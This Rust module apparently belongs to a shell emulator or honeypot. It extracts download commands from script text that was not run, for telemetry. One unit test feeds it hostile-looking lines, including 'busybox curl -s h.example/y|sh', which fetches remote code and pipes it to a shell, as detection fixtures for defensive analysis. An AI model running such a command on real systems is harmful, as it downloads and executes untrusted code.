//! What a script would have downloaded in the part the emulator could not read.
//!
//! An unsupported construct stops the script there, but the commands written after it are
//! still evidence. This is a rough reading for telemetry only: nothing here is executed and
//! no answer depends on it.

use crate::event::ParsedCommand;

/// Bytes read and commands reported.
const MAX_SCAN: usize = 64 * 1024;
const MAX_COMMANDS: usize = 256;

/// Words that may stand before the command word.
const BEFORE_A_COMMAND: &[&str] = &[
    "do", "then", "else", "elif", "while", "until", "if", "!", "{", "nohup", "exec", "sudo",
    "busybox", "command", "time",
];

/// Splits text into the words of its commands: quotes are taken off, and operators outside
/// quotes end a command.
fn commands(src: &[u8]) -> Vec<Vec<String>> {
    let mut all = Vec::new();
    let mut words = Vec::new();
    let mut word = Vec::new();
    let mut quote = None;
    let end = |word: &mut Vec<u8>, words: &mut Vec<String>| {
        if !word.is_empty() {
            words.push(String::from_utf8_lossy(word).into_owned());
            word.clear();
        }
    };
    for &b in src.iter().take(MAX_SCAN) {
        match quote {
            Some(q) if b == q => quote = None,
            Some(_) => word.push(b),
            None => match b {
                b'\'' | b'"' => quote = Some(b),
                b' ' | b'\t' | b'\r' => end(&mut word, &mut words),
                b'\n' | b';' | b'|' | b'&' | b'(' | b')' | b'<' | b'>' | b'`' => {
                    end(&mut word, &mut words);
                    if !words.is_empty() && all.len() < MAX_COMMANDS {
                        all.push(std::mem::take(&mut words));
                    }
                    words.clear();
                }
                _ => word.push(b),
            },
        }
    }
    end(&mut word, &mut words);
    if !words.is_empty() && all.len() < MAX_COMMANDS {
        all.push(words);
    }
    all
}

/// The double-quoted strings of a program in another language (`awk`), one to a line: a
/// command it was to run is written in one.
pub(super) fn literals(src: &[u8]) -> Vec<u8> {
    let mut out = Vec::new();
    let mut inside = false;
    let mut escaped = false;
    for &b in src.iter().take(MAX_SCAN) {
        match b {
            _ if escaped => {
                escaped = false;
                if inside {
                    out.push(b);
                }
            }
            b'\\' => escaped = true,
            b'"' => {
                if inside {
                    out.push(b'\n');
                }
                inside = !inside;
            }
            _ if inside => out.push(b),
            _ => {}
        }
    }
    out
}

/// The commands of `src` for the parsed form of a command-line event.
pub(super) fn parsed(src: &[u8]) -> Vec<ParsedCommand> {
    commands(src)
        .into_iter()
        .map(|words| ParsedCommand {
            words,
            redirections: Vec::new(),
            then: ";".to_owned(),
        })
        .collect()
}

/// A download command found in text that was not run.
#[derive(Debug, PartialEq, Eq)]
pub(super) struct Download {
    pub tool: String,
    pub argv: Vec<String>,
    pub url: String,
}

/// The download commands of `src`.
pub(super) fn downloads(src: &[u8]) -> Vec<Download> {
    let mut found = Vec::new();
    for words in commands(src) {
        let argv: Vec<String> = words
            .into_iter()
            .skip_while(|w| {
                BEFORE_A_COMMAND.contains(&w.as_str())
                    || w.split_once('=')
                        .is_some_and(|(n, _)| super::syntax::valid_name(n.as_bytes()))
            })
            .collect();
        let Some(name) = argv.first() else { continue };
        let tool = name.rsplit('/').next().unwrap_or_default();
        if !matches!(tool, "wget" | "curl" | "tftp" | "ftpget") {
            continue;
        }
        let args = argv.get(1..).unwrap_or_default();
        let url = args
            .iter()
            .find(|a| a.contains("://"))
            .or_else(|| args.iter().rev().find(|a| !a.starts_with('-')))
            .cloned();
        let Some(url) = url else { continue };
        found.push(Download {
            tool: tool.to_owned(),
            url,
            argv,
        });
    }
    found
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn downloads_are_found_behind_keywords_and_wrappers() {
        let d = downloads(
            b"select x in a; do wget 'http://h/a?b=1&c=2' -O /tmp/x; done\n\
              A=1 busybox curl -s h.example/y|sh",
        );
        let urls: Vec<_> = d
            .iter()
            .map(|d| (d.tool.as_str(), d.url.as_str()))
            .collect();
        assert_eq!(
            urls,
            [("wget", "http://h/a?b=1&c=2"), ("curl", "h.example/y")]
        );
        assert!(downloads(b"echo wget http://not/run").is_empty());
    }

    proptest::proptest! {
        #[test]
        fn literals_never_panic(src in proptest::collection::vec(proptest::num::u8::ANY, 0..512)) {
            proptest::prop_assert!(literals(&src).len() <= src.len());
        }

        #[test]
        fn never_panics(src in proptest::collection::vec(proptest::num::u8::ANY, 0..512)) {
            let _ = downloads(&src);
            let _ = parsed(&src);
        }
    }
}
